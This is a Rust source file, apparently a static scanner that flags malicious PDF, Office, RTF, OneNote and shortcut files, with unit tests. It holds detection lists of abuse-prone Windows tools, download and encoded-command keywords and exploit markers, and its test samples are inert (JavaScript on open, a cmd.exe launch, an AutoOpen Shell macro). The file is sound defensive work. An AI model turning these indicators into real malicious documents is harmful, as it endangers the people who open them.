//! Static exploit and macro checks for documents (PDF, legacy Office, RTF, OneNote), on the bytes only.
//! Returns "Document: <rule>" (threat) or "Suspicious document: <rule>".

const OLE: &[u8] = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1";
const ONENOTE: &[u8] = b"\xe4\x52\x5c\x7b\x8c\xd8\xa7\x4d";
// FileDataStoreObject GUID {BDE316E7-2665-4511-A4C4-8D4D0B7A9EAC}: an embedded file's data follows 36 bytes later
const ONE_FILE: &[u8] = b"\xe7\x16\xe3\xbd\x65\x26\x11\x45\xa4\xc4\x8d\x4d\x0b\x7a\x9e\xac";
const RUN_EXT: &[&str] = &[".exe", ".scr", ".hta", ".bat", ".cmd", ".js", ".jse", ".vbs", ".vbe", ".wsf", ".ps1", ".lnk"];
const AUTORUN: &[&str] = &["autoopen", "auto_open", "document_open", "workbook_open"];
const DANGER: &[&str] = &["shell", "urldownloadtofile", "createobject", "powershell", "xmlhttp"]; // "shell" covers WScript.Shell

pub const MACROS: &str = "Suspicious document: Office file with macros";
pub const AUTORUN_MACRO: &str = "Document: Auto-run macro runs commands";

fn find(hay: &[u8], needle: &[u8]) -> Option<usize> {
    hay.windows(needle.len()).position(|w| w.eq_ignore_ascii_case(needle))
}

fn has(hay: &[u8], needle: &str) -> bool {
    find(hay, needle.as_bytes()).is_some()
}

fn utf16(s: &str) -> Vec<u8> {
    s.bytes().flat_map(|b| [b, 0]).collect()
}

/// A file name ending in a runnable extension, as ASCII `(x.exe)` (PDF strings) or UTF-16 (OneNote properties).
fn names_program(data: &[u8], wide: bool) -> bool {
    RUN_EXT.iter().any(|e| {
        let n = if wide { utf16(e) } else { e.as_bytes().to_vec() };
        let step = if wide { 2 } else { 1 };
        let mut from = 0;
        while let Some(i) = find(&data[from..], &n) {
            let end = from + i + n.len();
            // the extension must end the name: ".js" but not ".json"
            if !data.get(end).is_some_and(|c| c.is_ascii_alphanumeric()) {
                return true;
            }
            from += i + step;
        }
        false
    })
}

// --- PDF -----------------------------------------------------------------------------

const PDF_KEYS: [&[u8]; 6] = [b"OpenAction", b"AA", b"JavaScript", b"JS", b"Launch", b"EmbeddedFile"];

/// Which of PDF_KEYS appear as names outside streams (with `#xx` escapes decoded, so /J#61vaScript counts),
/// and whether an uncompressed stream starts with an MZ header.
fn pdf_scan(data: &[u8]) -> ([bool; 6], bool) {
    let (mut seen, mut mz) = ([false; 6], false);
    let mut name = Vec::with_capacity(32);
    let hex = |c: Option<&u8>| c.and_then(|&c| (c as char).to_digit(16));
    let mut i = 0;
    while i < data.len() {
        // stream bodies are binary: skipping them avoids chance matches like "/JS " inside compressed data
        if data[i] == b's' && data[i..].starts_with(b"stream") && (i == 0 || !data[i - 1].is_ascii_alphabetic()) && matches!(data.get(i + 6), Some(b'\r' | b'\n')) {
            let body = i + 6 + if data[i + 6..].starts_with(b"\r\n") { 2 } else { 1 };
            mz |= data[body.min(data.len())..].starts_with(b"MZ");
            i = data[body.min(data.len())..].windows(9).position(|w| w == b"endstream").map_or(data.len(), |p| body + p + 9);
            continue;
        }
        if data[i] != b'/' {
            i += 1;
            continue;
        }
        i += 1;
        name.clear();
        while i < data.len() && !b" \t\r\n\x0c\0/()<>[]{}%".contains(&data[i]) && name.len() < 32 {
            if let (b'#', Some(a), Some(b)) = (data[i], hex(data.get(i + 1)), hex(data.get(i + 2))) {
                name.push((a * 16 + b) as u8);
                i += 3;
            } else {
                name.push(data[i]);
                i += 1;
            }
        }
        if let Some(k) = PDF_KEYS.iter().position(|k| *k == name.as_slice()) {
            seen[k] = true;
        }
    }
    (seen, mz)
}

const PDF_BUDGET: usize = 32 << 20; // inflated streams + embedded files of one PDF (zip-bomb guard)

pub fn is_pdf(data: &[u8]) -> bool {
    data[..data.len().min(1024)].windows(5).any(|w| w == b"%PDF-")
}

/// What a PDF's streams hold: ordinary FlateDecode streams inflated and joined (object streams hide /JavaScript
/// and /OpenAction there, and scripts live in them), and embedded files with their names.
pub struct Pdf {
    pub inflated: Vec<u8>,
    pub files: Vec<(String, Vec<u8>)>,
}

fn find_at(hay: &[u8], needle: &[u8], from: usize) -> Option<usize> {
    hay.get(from..)?.windows(needle.len()).position(|w| w == needle).map(|i| from + i)
}

/// Inflates a zlib stream, keeping what decoded before an error (malformed streams are common in malware).
fn inflate(raw: &[u8], cap: usize) -> Vec<u8> {
    use std::io::Read;
    let (mut out, mut buf) = (vec![], [0u8; 16384]);
    let mut d = flate2::read::ZlibDecoder::new(raw);
    while out.len() < cap {
        match d.read(&mut buf) {
            Ok(0) | Err(_) => break,
            Ok(n) => out.extend_from_slice(&buf[..n.min(cap - out.len())]),
        }
    }
    out
}

fn number_after(data: &[u8], at: usize) -> Option<u32> {
    let s: String = data.get(at..)?.iter().skip_while(|b| b.is_ascii_whitespace()).take_while(|b| b.is_ascii_digit()).map(|&b| b as char).collect();
    s.parse().ok()
}

/// `/F` as a whole key (not /Filter, /FlateDecode, /Fit).
fn key_f(data: &[u8], from: usize, to: usize) -> Option<usize> {
    let mut i = from;
    while let Some(at) = find_at(&data[..to.min(data.len())], b"/F", i) {
        if !data.get(at + 2).is_some_and(|c| c.is_ascii_alphanumeric()) {
            return Some(at + 2);
        }
        i = at + 2;
    }
    None
}

/// {object number of an embedded file stream: its file name}, from Filespecs `<</F(name) /EF<</F 12 0 R>>>>`.
fn filespec_names(data: &[u8]) -> std::collections::HashMap<u32, String> {
    let mut out = std::collections::HashMap::new();
    let mut i = 0;
    while let Some(ef) = find_at(data, b"/EF", i) {
        i = ef + 3;
        let Some(obj) = key_f(data, ef + 3, ef + 64).and_then(|f| number_after(data, f)) else { continue };
        // the name sits in the same dictionary, usually before /EF
        let from = ef.saturating_sub(512);
        let name = key_f(data, from, ef).map(|f| f + data[f..].iter().take_while(|b| b.is_ascii_whitespace()).count())
            .filter(|&f| data.get(f) == Some(&b'('))
            .map(|f| data[f + 1..].iter().take_while(|&&b| b != b')').take(200).filter(|b| b.is_ascii_graphic() || **b == b' ').map(|&b| b as char).collect::<String>());
        if let Some(n) = name.map(|n| n.rsplit(['/', '\\']).next().unwrap_or("").to_string()).filter(|n| !n.is_empty()) {
            out.insert(obj, n);
        }
    }
    out
}

pub fn pdf_parts(data: &[u8]) -> Pdf {
    let mut pdf = Pdf { inflated: vec![], files: vec![] };
    if !is_pdf(data) {
        return pdf;
    }
    let names = filespec_names(data);
    let (mut i, mut left, mut count) = (0, PDF_BUDGET, 0);
    while let Some(s) = find_at(data, b"stream", i) {
        i = s + 6;
        let body = match &data[s + 6..] {
            r if r.starts_with(b"\r\n") => s + 8,
            r if r.starts_with(b"\n") || r.starts_with(b"\r") => s + 7,
            _ => continue,
        };
        if s > 0 && data[s - 1].is_ascii_alphabetic() {
            continue; // "endstream"
        }
        let end = find_at(data, b"endstream", body).unwrap_or(data.len());
        let head = &data[s.saturating_sub(4096)..s];
        // the stream's own dictionary: after its "obj" and after any earlier stream's body
        let after_prev = head.windows(9).rposition(|w| w == b"endstream").map_or(0, |p| p + 9);
        let obj_at = head.windows(3).rposition(|w| w == b"obj").unwrap_or(0).max(after_prev);
        let dict = &head[obj_at..];
        let obj = String::from_utf8_lossy(&head[obj_at.saturating_sub(24)..obj_at]).split_whitespace().rev().nth(1).and_then(|n| n.parse::<u32>().ok());
        let has = |k: &[u8]| dict.windows(k.len()).any(|w| w == k);
        let flate = has(b"/FlateDecode") || [b"/Fl ", b"/Fl/", b"/Fl]"].iter().any(|k| has(*k));
        let raw = &data[body..end];
        if has(b"/EmbeddedFile") {
            let bytes = if flate { inflate(raw, left) } else { raw[..raw.len().min(left)].to_vec() };
            left -= bytes.len();
            let name = obj.and_then(|o| names.get(&o).cloned()).unwrap_or_else(|| format!("embedded{}.bin", pdf.files.len() + 1));
            pdf.files.push((name, bytes));
        } else if flate {
            let bytes = inflate(raw, left);
            left -= bytes.len();
            pdf.inflated.extend(bytes);
            pdf.inflated.push(b'\n');
        }
        i = end;
        count += 1;
        if left == 0 || count > 20000 {
            break;
        }
    }
    pdf
}

pub fn check_pdf(data: &[u8], parts: &Pdf) -> Vec<String> {
    let (raw, mz) = pdf_scan(data);
    let (inner, _) = pdf_scan(&parts.inflated);
    let [open, aa, js1, js2, launch, embedded] = std::array::from_fn(|k| raw[k] || inner[k]);
    let mz = mz || parts.files.iter().any(|f| f.1.starts_with(b"MZ"));
    let mut out = vec![];
    if (open || aa) && (js1 || js2) {
        out.push("Document: PDF runs JavaScript on open".into());
    }
    if launch {
        out.push("Document: PDF launches a program".into());
    }
    let named = parts.files.iter().any(|f| names_program(f.0.as_bytes(), false));
    if embedded && (mz || named || names_program(data, false)) {
        out.push("Suspicious document: PDF carries a program".into());
    }
    out
}

// --- Windows shortcuts (.lnk) ------------------------------------------------------------

const LNK: &[u8] = b"\x4c\0\0\0\x01\x14\x02\0\0\0\0\0\xc0\0\0\0\0\0\0\x46";
const HOSTS: &[&str] = &["powershell", "pwsh", "cmd.exe", "mshta", "rundll32", "wscript", "cscript", "regsvr32", "certutil", "bitsadmin", "conhost"];

/// (target, arguments) of a shortcut (MS-SHLLINK). The target text also holds the readable names of the ID
/// list, the environment-variable block and LinkInfo's path, since malware uses whichever hides it best.
pub fn lnk_command(data: &[u8]) -> Option<(String, String)> {
    if !data.starts_with(LNK) {
        return None;
    }
    let u16at = |o: usize| data.get(o..o + 2).map(|b| u16::from_le_bytes([b[0], b[1]]) as usize);
    let u32at = |o: usize| data.get(o..o + 4).map(|b| u32::from_le_bytes(b.try_into().unwrap()) as usize);
    let printable = |b: &[u8]| -> String { b.iter().filter(|&&c| c != 0).map(|&c| if c.is_ascii_graphic() || c == b' ' { c as char } else { ' ' }).collect() };
    let flags = u32at(0x14)?;
    let (mut p, mut target) = (0x4c, String::new());
    if flags & 1 != 0 {
        let n = u16at(p)?;
        target += &printable(data.get(p + 2..p + 2 + n)?);
        p += 2 + n;
    }
    if flags & 2 != 0 {
        let n = u32at(p)?;
        let info = data.get(p..p + n)?;
        if let Some(base) = info.get(u32at(p + 0x10)?..) {
            target += " ";
            target += &printable(&base[..base.iter().position(|&b| b == 0).unwrap_or(base.len())]);
        }
        p += n;
    }
    let wide = flags & 0x80 != 0;
    let mut args = String::new();
    for bit in [0x4, 0x8, 0x10, 0x20, 0x40] {
        if flags & bit == 0 {
            continue;
        }
        let len = u16at(p)? * if wide { 2 } else { 1 };
        let raw = data.get(p + 2..p + 2 + len)?;
        let s = if wide { String::from_utf16_lossy(&raw.chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect::<Vec<_>>()) } else { printable(raw) };
        match bit {
            0x8 => target = format!("{target} {s}"),
            0x20 => args = s,
            _ => {}
        }
        p += 2 + len;
    }
    // EnvironmentVariableDataBlock (signature 0xA0000001): the target with %VARS%, ANSI then UTF-16
    if let Some(e) = data.get(p..).and_then(|x| x.windows(4).position(|w| w == b"\x01\0\0\xa0")) {
        target += " ";
        target += &printable(data.get(p + e + 4..(p + e + 4 + 260).min(data.len())).unwrap_or(&[]));
    }
    Some((target, args))
}

fn lnk(data: &[u8]) -> Vec<String> {
    let Some((target, args)) = lnk_command(data) else { return vec![] };
    let (t, a) = (target.to_lowercase(), format!(" {}", args.to_lowercase()));
    let mut out = vec![];
    if let Some(host) = HOSTS.iter().find(|h| t.contains(*h) || a.trim_start().starts_with(*h)) {
        let ps = host.starts_with('p');
        let encoded = (ps && [" -enc", " -e ", " -ec "].iter().any(|k| a.contains(k))) || a.contains("-encodedcommand") || a.contains("frombase64");
        let download = ["http://", "https://", "downloadstring", "downloadfile", "invoke-webrequest", "iwr ", "start-bitstransfer", "net.webclient", "\\\\"].iter().any(|k| a.contains(k));
        if encoded || download {
            out.push(format!("Shortcut: runs {host} with {} arguments", if encoded { "encoded" } else { "download" }));
        } else if a.contains("hidden") || args.len() > 1024 {
            out.push(format!("Suspicious shortcut: runs {host} {}", if a.contains("hidden") { "in a hidden window" } else { "with padded arguments" }));
        }
    }
    out.extend(crate::script::check(format!("{target} {args}").as_bytes()));
    out
}

// --- OneNote embedded files -----------------------------------------------------------------

/// Embedded files of a OneNote section (FileDataStoreObject: GUID, u64 length, 12 bytes, data), named by what
/// they hold so the matching checks run on them.
fn onenote_files(data: &[u8]) -> Vec<(String, Vec<u8>)> {
    let (mut out, mut from, mut left) = (vec![], 0, PDF_BUDGET);
    while let Some(at) = find_at(data, ONE_FILE, from) {
        from = at + 16;
        let Some(len) = data.get(at + 16..at + 24).map(|b| u64::from_le_bytes(b.try_into().unwrap()) as usize) else { break };
        let start = at + 36;
        let body = data.get(start..start.saturating_add(len.min(left)).min(data.len())).unwrap_or(&[]);
        if body.is_empty() {
            continue;
        }
        let l = String::from_utf8_lossy(&body[..body.len().min(4096)]).to_lowercase();
        let ext = if body.starts_with(b"MZ") { "exe" } else if body.starts_with(b"PK\x03\x04") { "zip" } else if body.starts_with(b"%PDF") { "pdf" }
            else if l.contains("<hta:") || l.contains("<script") { "hta" } else if l.contains("@echo") || l.contains("cmd /c") { "bat" }
            else if l.contains("createobject") || l.contains("wscript") { "vbs" } else { "bin" };
        left -= body.len();
        out.push((format!("embedded{}.{ext}", out.len() + 1), body.to_vec()));
        if left == 0 {
            break;
        }
    }
    out
}

/// Files inside a PDF or OneNote document, scanned like archive members.
pub fn embedded(data: &[u8]) -> Vec<(String, Vec<u8>)> {
    if is_pdf(data) {
        pdf_parts(data).files
    } else if data.starts_with(ONENOTE) {
        onenote_files(data)
    } else {
        vec![]
    }
}

// --- Office macros -------------------------------------------------------------------

/// MS-OVBA decompression of one compressed container (VBA module source). Stops at the first bad chunk, so a
/// container cut off by the OLE sector layout still yields its first part.
fn ovba(data: &[u8]) -> Vec<u8> {
    let mut out = vec![];
    if data.first() != Some(&1) {
        return out;
    }
    let mut p = 1;
    while p + 2 <= data.len() && out.len() < 1 << 20 {
        let h = u16::from_le_bytes([data[p], data[p + 1]]) as usize;
        if (h >> 12) & 7 != 3 {
            break;
        }
        let end = (p + (h & 0xfff) + 3).min(data.len());
        p += 2;
        let start = out.len();
        if h & 0x8000 == 0 {
            out.extend_from_slice(&data[p..(p + 4096).min(data.len())]);
            p += 4096;
            continue;
        }
        while p < end {
            let flags = data[p];
            p += 1;
            for bit in 0..8 {
                if p >= end {
                    break;
                }
                if flags >> bit & 1 == 0 {
                    out.push(data[p]);
                    p += 1;
                    continue;
                }
                let Some(t) = data.get(p..p + 2).map(|b| u16::from_le_bytes([b[0], b[1]]) as usize) else { return out };
                p += 2;
                let d = out.len() - start;
                let mut bits = 4;
                while (1 << bits) < d && bits < 12 {
                    bits += 1;
                }
                let (len, off) = ((t & (0xffff >> bits)) + 3, (t >> (16 - bits)) + 1);
                if off > d {
                    return out; // corrupt
                }
                for _ in 0..len {
                    out.push(out[out.len() - off]);
                }
            }
        }
        p = end;
    }
    out
}

pub fn is_ole(data: &[u8]) -> bool {
    data.starts_with(OLE)
}

/// A stream name: MSI tables store theirs packed two characters per UTF-16 unit (0x3800..0x4840).
fn ole_name(units: &[u16]) -> String {
    const T: &[u8; 64] = b"0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz._";
    let mut s = String::new();
    for &c in units {
        match c {
            0x3800..0x4800 => { s.push(T[(c - 0x3800) as usize & 63] as char); s.push(T[((c - 0x3800) >> 6) as usize & 63] as char) }
            0x4800..0x4840 => s.push(T[(c - 0x4800) as usize] as char),
            0x4840 => s.push('!'),
            0..0x20 | 0x2f | 0x5c => {} // \x05SummaryInformation, \x01CompObj; no path separators
            _ => s.extend(char::from_u32(c as u32)),
        }
    }
    s
}

/// Every stream of an OLE2 compound file (MS-CFB): legacy Office, .msi, Outlook .msg, OLE objects inside OOXML.
/// At most 2000 streams and PDF_BUDGET bytes in all; sector chains are cut at the FAT's length, so loops end.
pub fn ole_streams(data: &[u8]) -> Vec<(String, Vec<u8>)> {
    const END: u32 = 0xffff_fffa; // and above: free / end of chain / FAT / DIFAT markers
    let mut out = vec![];
    let u16at = |o: usize| data.get(o..o + 2).map_or(0, |b| u16::from_le_bytes([b[0], b[1]]) as u32);
    let u32at = |b: &[u8], o: usize| b.get(o..o + 4).map_or(u32::MAX, |b| u32::from_le_bytes(b.try_into().unwrap()));
    let shift = u16at(0x1e);
    if !is_ole(data) || !(9..=12).contains(&shift) {
        return out;
    }
    let ss = 1usize << shift;
    let sector = |s: u32| (s as usize + 1).checked_mul(ss).and_then(|o| data.get(o..o + ss));
    let mut fat_secs: Vec<u32> = (0..109).map(|i| u32at(data, 0x4c + i * 4)).filter(|&s| s < END).collect();
    let (mut d, mut hops) = (u32at(data, 0x44), 0);
    while d < END && hops < 10_000 {
        let Some(sec) = sector(d) else { break };
        fat_secs.extend((0..ss / 4 - 1).map(|i| u32at(sec, i * 4)).filter(|&s| s < END));
        d = u32at(sec, ss - 4);
        hops += 1;
    }
    let fat: Vec<u32> = fat_secs.iter().filter_map(|&s| sector(s)).flat_map(|sec| sec.chunks_exact(4).map(|c| u32::from_le_bytes(c.try_into().unwrap()))).collect();
    let chain = |start: u32, cap: usize| {
        let (mut v, mut s, mut n) = (vec![], start, 0);
        while s < END && v.len() < cap && n <= fat.len() {
            let Some(b) = sector(s) else { break };
            v.extend_from_slice(b);
            s = fat.get(s as usize).copied().unwrap_or(u32::MAX);
            n += 1;
        }
        v.truncate(cap);
        v
    };
    let dir = chain(u32at(data, 0x30), 2001 * 128);
    let Some(root) = dir.get(..128) else { return out };
    let size_of = |e: &[u8]| if shift == 9 { u32at(e, 120) as usize } else { e.get(120..128).map_or(0, |b| u64::from_le_bytes(b.try_into().unwrap()) as usize) };
    let cutoff = u32at(data, 0x38) as usize;
    let mini = chain(u32at(root, 116), size_of(root).min(PDF_BUDGET));
    let minifat: Vec<u32> = chain(u32at(data, 0x3c), (u32at(data, 0x40) as usize).saturating_mul(ss).min(64 << 20))
        .chunks_exact(4).map(|c| u32::from_le_bytes(c.try_into().unwrap())).collect();
    let mss = 1usize << u16at(0x20).min(12);
    let mut left = PDF_BUDGET;
    for e in dir.chunks_exact(128).skip(1) {
        if e[66] != 2 {
            continue; // storages and empty slots
        }
        let size = size_of(e).min(left);
        let start = u32at(e, 116);
        let body = if size_of(e) < cutoff {
            let (mut v, mut s, mut n) = (vec![], start, 0);
            while s < END && v.len() < size && n <= minifat.len() {
                let Some(b) = mini.get(s as usize * mss..s as usize * mss + mss) else { break };
                v.extend_from_slice(b);
                s = minifat.get(s as usize).copied().unwrap_or(u32::MAX);
                n += 1;
            }
            v.truncate(size);
            v
        } else {
            chain(start, size)
        };
        // name length in bytes, with the terminating NUL
        let units: Vec<u16> = e[..(u16::from_le_bytes([e[64], e[65]]) as usize).min(64).saturating_sub(2)]
            .chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect();
        left -= body.len();
        out.push((ole_name(&units), body));
        if left == 0 || out.len() >= 2000 {
            break;
        }
    }
    out
}

pub const XLM_EXEC: &str = "Document: Excel 4.0 macro runs commands";

/// Excel 4.0 macros in a BIFF8 Workbook stream: a BOUNDSHEET of type macro sheet, and FORMULA records calling
/// EXEC/CALL/REGISTER (ptgFuncVar 0x22/0x42/0x62 + argc + function 110/150/149) or naming URLDownloadToFile.
fn xls_xlm(wb: &[u8]) -> Vec<String> {
    let (mut p, mut sheet, mut hidden, mut calls) = (0, false, false, false);
    while p + 4 <= wb.len() {
        let (t, n) = (u16::from_le_bytes([wb[p], wb[p + 1]]), u16::from_le_bytes([wb[p + 2], wb[p + 3]]) as usize);
        let body = &wb[p + 4..(p + 4 + n).min(wb.len())];
        match t {
            0x85 if body.len() >= 6 && body[5] == 1 => { sheet = true; hidden |= body[4] & 3 == 2 }
            0x06 if body.len() > 22 => calls |= body[22..].windows(4).any(|w| matches!(w[0], 0x22 | 0x42 | 0x62) && [110, 150, 149].contains(&(u16::from_le_bytes([w[2], w[3]]) & 0x7fff))),
            _ => {}
        }
        p += 4 + n;
    }
    let text = String::from_utf8_lossy(wb).to_lowercase();
    if !sheet {
        vec![]
    } else if calls || text.contains("urldownloadtofile") {
        vec![XLM_EXEC.into()]
    } else if hidden || text.contains("auto_open") {
        vec!["Suspicious document: hidden or auto-run Excel 4.0 macro sheet".into()]
    } else {
        vec![MACROS.into()]
    }
}

fn has_vba(data: &[u8]) -> bool {
    find(data, &utf16("_VBA_PROJECT")).is_some() || has(data, "_VBA_PROJECT") || find(data, b"\x00Attribut").is_some()
}

/// An OLE2 file (legacy .doc/.xls/.ppt or an OOXML vbaProject.bin) with an auto-run macro that runs commands
/// or downloads. Module source is compressed; each container starts `01 hh hh 00 "Attribut"`.
pub fn vba_autorun(data: &[u8]) -> bool {
    let mut text: Vec<u8> = data.iter().filter(|&&b| b != 0).copied().collect();
    let mut from = 0;
    while let Some(i) = data[from..].windows(9).position(|w| w == b"\x00Attribut") {
        let at = from + i;
        if at >= 3 && data[at - 3] == 1 {
            text.extend(ovba(&data[at - 3..]));
        }
        from = at + 1;
    }
    AUTORUN.iter().any(|a| has(&text, a)) && DANGER.iter().any(|d| has(&text, d))
}

// --- entry ----------------------------------------------------------------------------

/// Findings for a document's bytes; picks the format by its magic, so a renamed file is still checked.
pub fn check(data: &[u8]) -> Vec<String> {
    if is_pdf(data) {
        check_pdf(data, &pdf_parts(data))
    } else if data.starts_with(LNK) {
        lnk(data)
    } else if data.starts_with(OLE) {
        let xlm: Vec<String> = ole_streams(data).iter().filter(|s| s.0 == "Workbook" || s.0 == "Book").flat_map(|s| xls_xlm(&s.1)).collect();
        if !xlm.is_empty() {
            xlm
        } else if !has_vba(data) {
            vec![]
        } else if vba_autorun(data) {
            vec![AUTORUN_MACRO.into()]
        } else {
            vec![MACROS.into()]
        }
    } else if data.starts_with(b"{\\rt") {
        // Word accepts any "{\rt..." header, so exploits often drop the "f"
        let obj = has(data, "\\objdata");
        let eq = ["equation.3", "equation native", "4571756174696f6e2e33", "4571756174696f6e204e6174697665"];
        if obj && eq.iter().any(|e| has(data, e)) {
            vec!["Document: RTF Equation Editor exploit (CVE-2017-11882 family)".into()]
        } else if obj && has(data, "\\objupdate") {
            vec!["Suspicious document: RTF object updates itself on open".into()]
        } else {
            vec![]
        }
    } else if data.starts_with(ONENOTE) {
        let mut mz = false;
        let mut from = 0;
        while let Some(i) = data[from..].windows(16).position(|w| w == ONE_FILE) {
            from += i + 16;
            mz |= data.get(from + 20..).is_some_and(|d| d.starts_with(b"MZ"));
        }
        if from > 0 && (mz || names_program(data, true)) {
            vec!["Document: OneNote with embedded program".into()]
        } else {
            vec![]
        }
    } else {
        vec![]
    }
}

#[cfg(test)]
pub mod tests {
    use super::*;

    /// MS-OVBA container holding `text` as literals only (enough for tests; real files use copy tokens too).
    fn ovba_literal(text: &[u8]) -> Vec<u8> {
        let mut body = vec![];
        for c in text.chunks(8) {
            body.push(0);
            body.extend_from_slice(c);
        }
        let h = (body.len() + 2 - 3) as u16 | 0b011 << 12 | 0x8000;
        let mut out = vec![1];
        out.extend(h.to_le_bytes());
        out.extend(body);
        out
    }

    fn ole(body: &[u8]) -> Vec<u8> {
        let mut v = OLE.to_vec();
        v.extend(vec![0; 500]);
        v.extend(utf16("_VBA_PROJECT"));
        v.extend(body);
        v
    }

    #[test]
    fn pdf_rules() {
        assert_eq!(check(b"%PDF-1.7\n1 0 obj<</OpenAction 2 0 R>>\n2 0 obj<</S/JavaScript/JS(app.alert(1))>>"),
                   ["Document: PDF runs JavaScript on open"]);
        // hex-escaped names
        assert_eq!(check(b"%PDF-1.4\n<</AA<</O<</S/J#61vaScript/J#53 (x)>>>>>>"), ["Document: PDF runs JavaScript on open"]);
        assert_eq!(check(b"%PDF-1.4\n<</OpenAction<</S/Launch/F(cmd.exe)>>>>"), ["Document: PDF launches a program"]);
        assert_eq!(check(b"%PDF-1.4\n<</Type/EmbeddedFile/Length 4>>stream\nMZ\x90\0endstream"),
                   ["Suspicious document: PDF carries a program"]);
        assert_eq!(check(b"%PDF-1.4\n<</Type/Filespec/F(invoice.js)/EF<</F 3 0 R>>>>3 0 obj<</Type/EmbeddedFile>>"),
                   ["Suspicious document: PDF carries a program"]);
        // a normal PDF: OpenAction for the first view, JavaScript-looking bytes only inside a stream, a .json attachment
        assert!(check(b"%PDF-1.4\n<</OpenAction[3 0 R/Fit]>>stream\n/JS /JavaScript endstream<</Type/EmbeddedFile/F(data.json)>>").is_empty());
    }

    #[test]
    fn ovba_copy_tokens() {
        // literals "abc", then a copy token: offset 3, length 6
        assert_eq!(ovba(&[1, 0x05, 0xb0, 0x08, b'a', b'b', b'c', 0x03, 0x20]), b"abcabcabc");
        assert_eq!(ovba(&ovba_literal(b"Attribute VB_Name")), b"Attribute VB_Name");
    }

    #[test]
    fn office_macros() {
        assert!(check(&OLE.repeat(10)).is_empty());
        assert_eq!(check(&ole(&ovba_literal(b"Attribute VB_Name = \"M\"\r\nSub Hello()\r\nEnd Sub"))), [MACROS]);
        let src = b"Attribute VB_Name = \"ThisDocument\"\r\nSub AutoOpen()\r\nShell \"calc\"\r\nEnd Sub";
        assert_eq!(check(&ole(&ovba_literal(src))), [AUTORUN_MACRO]);
        // auto-run without a dangerous call stays "macros"
        assert_eq!(check(&ole(&ovba_literal(b"Attribute VB_Name = \"A\"\r\nSub Document_Open()\r\nMsgBox 1\r\nEnd Sub"))), [MACROS]);
    }

    #[test]
    fn rtf_rules() {
        assert_eq!(check(b"{\\rtf1{\\object\\objemb{\\*\\objclass Equation.3}{\\*\\objdata 0105}}}"),
                   ["Document: RTF Equation Editor exploit (CVE-2017-11882 family)"]);
        assert_eq!(check(b"{\\rtx{\\object\\objemb{\\*\\objdata 01050000020000000b0000004571756174696f6e2e3300}}}"),
                   ["Document: RTF Equation Editor exploit (CVE-2017-11882 family)"]);
        assert_eq!(check(b"{\\rtf1{\\object\\objautlink\\objupdate{\\*\\objdata 0105}}}"),
                   ["Suspicious document: RTF object updates itself on open"]);
        assert!(check(b"{\\rtf1\\ansi Hello {\\b world}}").is_empty());
    }

    #[test]
    fn onenote_rules() {
        let one = |payload: &[u8], name: &str| {
            let mut v = ONENOTE.to_vec();
            v.extend(vec![0; 100]);
            v.extend(utf16(name));
            v.extend(ONE_FILE);
            v.extend(vec![0; 20]);
            v.extend(payload);
            v
        };
        assert_eq!(check(&one(b"MZ\x90\0", "photo.png")), ["Document: OneNote with embedded program"]);
        assert_eq!(check(&one(b"<html>", "Open.hta")), ["Document: OneNote with embedded program"]);
        assert!(check(&one(b"\x89PNG", "photo.png")).is_empty());
        assert!(check(&one(b"{}", "data.json")).is_empty());
    }

    /// A minimal OLE2 file (512-byte sectors): streams under 4096 bytes go to the mini stream, like real files.
    /// Up to 3 streams (one directory sector).
    pub fn cfb(streams: &[(&str, &[u8])]) -> Vec<u8> {
        const EOC: u32 = 0xffff_fffe;
        fn put(data: &[u8], fat: &mut Vec<u32>, secs: &mut Vec<u8>) -> u32 {
            let start = fat.len() as u32;
            let n = data.len().div_ceil(512).max(1);
            for k in 0..n {
                fat.push(if k + 1 < n { start + k as u32 + 1 } else { EOC });
            }
            let base = secs.len();
            secs.extend(data);
            secs.resize(base + n * 512, 0);
            start
        }
        let entry = |name: &str, kind: u8, start: u32, size: usize| {
            let mut e = vec![0u8; 128];
            let w: Vec<u8> = name.encode_utf16().chain([0]).flat_map(|c| c.to_le_bytes()).collect();
            e[..w.len()].copy_from_slice(&w);
            e[64..66].copy_from_slice(&(w.len() as u16).to_le_bytes());
            e[66] = kind;
            e[68..80].copy_from_slice(&[0xff; 12]); // no siblings or child
            e[116..120].copy_from_slice(&start.to_le_bytes());
            e[120..128].copy_from_slice(&(size as u64).to_le_bytes());
            e
        };
        // sectors: 0 FAT, 1 directory, 2 mini FAT, then the mini stream and the big streams
        let (mut fat, mut secs) = (vec![0xffff_fffd, EOC, EOC], vec![]);
        let (mut mini, mut minifat, mut dir) = (vec![], vec![], vec![]);
        for (name, body) in streams {
            let start = if body.len() < 4096 {
                let s = minifat.len() as u32;
                let n = body.len().div_ceil(64).max(1);
                minifat.extend((0..n).map(|k| if k + 1 < n { s + k as u32 + 1 } else { EOC }));
                mini.extend_from_slice(body);
                mini.resize(minifat.len() * 64, 0);
                s
            } else {
                u32::MAX // set below
            };
            dir.push((name.to_string(), start, body.to_vec()));
        }
        let mini_start = put(&mini, &mut fat, &mut secs);
        let mut dir_sec = entry("Root Entry", 5, mini_start, mini.len());
        for (name, start, body) in &dir {
            let start = if *start == u32::MAX { put(body, &mut fat, &mut secs) } else { *start };
            dir_sec.extend(entry(name, 2, start, body.len()));
        }
        dir_sec.resize(512, 0);
        let words = |v: &[u32]| { let mut s: Vec<u8> = v.iter().flat_map(|x| x.to_le_bytes()).collect(); s.resize(512, 0xff); s };
        let mut h = OLE.to_vec();
        h.resize(512, 0);
        for (at, v) in [(0x2c, 1u32), (0x30, 1), (0x38, 4096), (0x3c, 2), (0x40, 1), (0x44, EOC), (0x4c, 0)] {
            h[at..at + 4].copy_from_slice(&v.to_le_bytes());
        }
        h[0x1e..0x22].copy_from_slice(&[9, 0, 6, 0]);
        h[0x50..].fill(0xff);
        [h, words(&fat), dir_sec, words(&minifat), secs].concat()
    }

    #[test]
    fn ole_streams_are_read() {
        let big: Vec<u8> = (0..5000u32).map(|i| i as u8).collect();
        let f = cfb(&[("\u{5}SummaryInformation", b"summary"), ("Data", &big), ("WordDocument", &[7; 100])]);
        assert_eq!(ole_streams(&f), [("SummaryInformation".to_string(), b"summary".to_vec()), ("Data".into(), big), ("WordDocument".into(), vec![7; 100])]);
        assert_eq!(ole_name(&[0x4840, 0x3800 + 10 + (11 << 6), 0x4800 + 12]), "!ABC"); // MSI table names
        assert!(ole_streams(&f[..600]).len() < 3); // cut short: no panic
    }

